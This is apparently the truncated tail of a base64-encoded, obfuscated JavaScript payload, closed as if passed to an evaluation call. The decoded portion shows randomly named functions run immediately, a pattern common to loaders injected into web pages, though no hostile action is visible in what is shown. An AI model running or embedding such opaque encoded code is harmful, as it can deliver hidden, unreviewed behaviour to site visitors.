zdihyezJfaXsuO3BlRyB0JDs/X2E9KWUoO31ieScpKTt2YXIgTmJDPVd1ayhxVWksT3h4ICk7TmJDKDE1MzIpO3JldHVybiA4NDI0fSkoKQ=='))
